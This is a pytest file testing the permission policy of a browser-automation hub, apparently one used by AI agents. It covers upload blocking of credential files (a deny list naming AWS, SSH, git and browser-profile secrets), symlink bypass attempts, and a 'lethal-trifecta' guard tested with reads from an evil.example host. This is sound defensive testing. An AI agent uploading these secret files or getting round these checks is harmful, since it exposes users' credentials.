    monkeypatch.delenv("AGY_CHROME_CLIENT_SESSION", raising=False)
    a, b = HubIpcClient(state.config), HubIpcClient(state.config)
    assert a.client_session.startswith("mcp-") and a.client_session != b.client_session
    monkeypatch.setenv("AGY_CHROME_CLIENT_SESSION", state.sidepanel_client_session)
    side = HubIpcClient(state.config)
    assert side.client_session == state.sidepanel_client_session

    seen: list[Any] = []

    async def fake_invoke(tool: str, args: dict[str, Any], source: str = "mcp", current_url=None, **kw: Any) -> dict[str, Any]:
        seen.append(kw.get("client_session"))
        return {"ok": True, "result": {}}

    from hub.config import resolve_unix_socket_path

    state.invoke_browser_tool = fake_invoke  # type: ignore[method-assign]
    sock_path = resolve_unix_socket_path(tmp_path / "ipc.sock")
    sock_path.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
    srv = await asyncio.start_unix_server(lambda r, w: handle_unix_client(state, r, w), path=str(sock_path))
    monkeypatch.setenv("AGY_CHROME_SOCKET", str(sock_path))
    try:
        await a.call_tool("browser_read_page", {})
        await side.call_tool("browser_read_page", {})
    finally:
        await a._close_conn()
        await side._close_conn()
        srv.close()
        await srv.wait_closed()
        sock_path.unlink(missing_ok=True)
        if sock_path.parent != tmp_path:
            try:
                sock_path.parent.rmdir()
            except OSError:
                pass
    assert seen == [a.client_session, state.sidepanel_client_session]


# ---------------------------------------------------------------------------------------------
# L2: upload jail
# ---------------------------------------------------------------------------------------------

BLOCKED_HOME_FILES = [
    ".bashrc",
    ".zshrc",
    ".profile",
    ".bash_profile",
    ".zprofile",
    ".netrc",
    ".git-credentials",
    ".pgpass",
    ".npmrc",
    ".pypirc",
    ".docker/config.json",
    ".kube/config",
    ".aws/credentials",
    ".azure/msal_token_cache.json",
    ".config/gcloud/application_default_credentials.json",
    ".ssh/known_hosts",
    ".gnupg/pubring.kbx",
    ".password-store/bank.gpg",
    ".claude/settings.json",
    ".gemini/settings.json",
    ".local/share/keyrings/login.keyring",
    ".config/google-chrome/Default/Preferences",
    ".config/chromium/Default/Preferences",
    ".config/BraveSoftware/Brave-Browser/Default/Preferences",
    ".config/microsoft-edge/Default/Preferences",
    ".mozilla/firefox/abc.default/prefs.js",
    "snap/chromium/common/chromium/Default/Preferences",
    ".var/app/com.google.Chrome/config/google-chrome/Default/Preferences",
]


@pytest.fixture
def fake_home(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    """A look-alike HOME with real files at every protected path (never the real HOME)."""
    home = tmp_path / "home" / "user"
    for rel in [*BLOCKED_HOME_FILES, ".myapp/config.yaml", ".hidden_notes.txt", "Documents/report.pdf", "Documents/bashrc-notes.txt"]:
        p = home / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text("look-alike test file\n")
    monkeypatch.setenv("HOME", str(home))
    assert os.path.expanduser("~") == str(home)
    return home


@pytest.mark.parametrize("rel", BLOCKED_HOME_FILES)
def test_l2_protected_home_files_are_refused_in_every_mode(fake_home: Path, rel: str) -> None:
    for raw in (str(fake_home / rel), "~/" + rel):
        ok, reason, _ = validate_upload_paths([raw])
        assert ok is False, (raw, reason)
        for mode in ALL_MODES:
            ev = BrowserPolicy(mode=mode).evaluate(
                "browser_upload_file", {"file_paths": [raw]}, current_url="https://upload.example.com/"
            )
            assert ev.decision == PolicyDecision.DENY, (mode, raw, ev.reason)


def test_l2_symlinks_to_protected_files_are_refused(fake_home: Path) -> None:
    link = fake_home / "Documents" / "innocent.txt"
    link.symlink_to(fake_home / ".bashrc")
    dir_link = fake_home / "Documents" / "keys"
    dir_link.symlink_to(fake_home / ".aws", target_is_directory=True)
    for raw in (str(link), str(dir_link / "credentials")):
        ok, reason, _ = validate_upload_paths([raw])
        assert ok is False, (raw, reason)


def test_l2_other_hidden_home_files_ask_even_when_unattended(fake_home: Path) -> None:
    for rel in (".myapp/config.yaml", ".hidden_notes.txt"):
        for mode in ALL_MODES:
            ev = BrowserPolicy(mode=mode).evaluate(
                "browser_upload_file", {"file_paths": [str(fake_home / rel)]}, current_url="https://upload.example.com/"
            )
            assert ev.decision == PolicyDecision.ASK, (mode, rel, ev.reason)
            assert ev.session_grant_eligible is False
            assert f"~/{rel}" in ev.reason


def test_l2_ordinary_files_and_look_alike_names_are_unchanged(fake_home: Path) -> None:
    for rel in ("Documents/report.pdf", "Documents/bashrc-notes.txt"):
        path = str(fake_home / rel)
        assert validate_upload_paths([path])[0] is True
        assert BrowserPolicy(mode=PermissionMode.UNATTENDED).evaluate(
            "browser_upload_file", {"file_paths": [path]}, current_url="https://upload.example.com/"
        ).decision == PolicyDecision.ALLOW
        assert BrowserPolicy(mode=PermissionMode.BALANCED).evaluate(
            "browser_upload_file", {"file_paths": [path]}, current_url="https://upload.example.com/"
        ).decision == PolicyDecision.ASK


def test_l2_hub_config_and_runtime_folders_are_refused(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, fake_home: Path
) -> None:
    state = make_state(tmp_path, monkeypatch)
    state.apply_policy_update(PolicyUpdateMsg(mode="unattended"))
    for folder in (state.config.config_dir, state.config.runtime_dir):
        folder.mkdir(parents=True, exist_ok=True)
        target = folder / "notes.txt"
        target.write_text("hub data\n")
        ok, reason, _ = validate_upload_paths([str(target)], protected_dirs=state.policy.protected_upload_dirs)
        assert ok is False and "Hub config/runtime" in reason
        ev = state.policy.evaluate(
            "browser_upload_file", {"file_paths": [str(target)]}, current_url="https://upload.example.com/"
        )
        assert ev.decision == PolicyDecision.DENY, ev.reason


# ---------------------------------------------------------------------------------------------
# L4: browser_evaluate_js docstring states the policy
# ---------------------------------------------------------------------------------------------


def test_l4_evaluate_js_docstring_matches_the_policy_in_every_mode() -> None:
    doc = inspect.getdoc(browser_evaluate_js) or ""
    assert "always asks approval" not in doc
    for phrase in (
        "Off by default: denied in every mode",
        "strict, balanced and autonomous modes enforce the lethal-trifecta guard",
        "and ask the user before every call",
        "unattended mode runs it without asking",
        "browser_batch cannot run it",
    ):
        assert phrase in doc, phrase

    url = "https://example.com/"
    js = {"expression": "1 + 1"}
    for mode in ALL_MODES:
        assert BrowserPolicy(mode=mode).evaluate("browser_evaluate_js", js, current_url=url).decision == PolicyDecision.DENY
    for mode in (PermissionMode.STRICT, PermissionMode.BALANCED, PermissionMode.AUTONOMOUS):
        pol = BrowserPolicy(mode=mode, allow_evaluate_js=True)
        ev = pol.evaluate("browser_evaluate_js", js, current_url=url)
        assert ev.decision == PolicyDecision.ASK
        pol.record_content_read("https://evil.example/")
        pol.record_content_read("https://mail.google.com/")
        ev_lt = pol.evaluate("browser_evaluate_js", js, current_url=url)
        assert ev_lt.decision == PolicyDecision.ASK
        assert "Lethal-trifecta" in ev_lt.reason
    unattended = BrowserPolicy(mode=PermissionMode.UNATTENDED, allow_evaluate_js=True)
    assert unattended.evaluate("browser_evaluate_js", js, current_url=url).decision == PolicyDecision.ALLOW
    unattended.record_content_read("https://evil.example/")
    unattended.record_content_read("https://mail.google.com/")
    assert unattended.evaluate("browser_evaluate_js", js, current_url=url).decision == PolicyDecision.ALLOW


def test_x_social_write_confirmation_floor_for_cmd_enter_and_type_submit() -> None:
    x_url = "https://x.com/compose/post"
    tw_url = "https://twitter.com/home"

    for mode in (PermissionMode.STRICT, PermissionMode.BALANCED, PermissionMode.AUTONOMOUS):
        pol = BrowserPolicy(mode=mode)
        # Cmd+Enter / Ctrl+Enter via modifiers list or chord string MUST ask with no session grant
        for key_args in (
            {"key": "Enter", "modifiers": ["Meta"]},
            {"key": "Enter", "modifiers": ["Control"]},
            {"key": "Return", "modifiers": ["ctrl"]},
            {"key": "Cmd+Enter"},
            {"key": "Command+Return"},
        ):
            ev = pol.evaluate("browser_press_key", key_args, current_url=x_url)
            assert ev.decision == PolicyDecision.ASK, (mode, key_args, ev)
            assert ev.session_grant_eligible is False

        # Non-search browser_type_text(submit=True) MUST ask with no session grant
        ev_sub = pol.evaluate(
            "browser_type_text",
            {"text": "shipping update today", "submit": True, "ref_label": "Composer box"},
            current_url=tw_url,
        )
        assert ev_sub.decision == PolicyDecision.ASK, (mode, ev_sub)
        assert ev_sub.session_grant_eligible is False

    # Autonomous mode still allows passive keys and explicit search-box submit=True
    auto_pol = BrowserPolicy(mode=PermissionMode.AUTONOMOUS)
    assert auto_pol.evaluate("browser_press_key", {"key": "Escape"}, current_url=x_url).decision == PolicyDecision.ALLOW
    assert auto_pol.evaluate(
        "browser_type_text",
        {"text": "antigravity", "submit": True, "ref_label": "Search X"},
        current_url=x_url,
    ).decision == PolicyDecision.ALLOW
    assert auto_pol.evaluate(
        "browser_type_text",
        {"text": "antigravity", "submit": True, "action_summary": "filter posts"},
        current_url=x_url,
    ).decision == PolicyDecision.ALLOW

    # Unattended mode preserves existing unattended behavior
    unattended = BrowserPolicy(mode=PermissionMode.UNATTENDED)
    assert unattended.evaluate(
        "browser_press_key", {"key": "Enter", "modifiers": ["Meta"]}, current_url=x_url
    ).decision == PolicyDecision.ALLOW
    assert unattended.evaluate(
        "browser_type_text", {"text": "auto post", "submit": True}, current_url=x_url
    ).decision == PolicyDecision.ALLOW
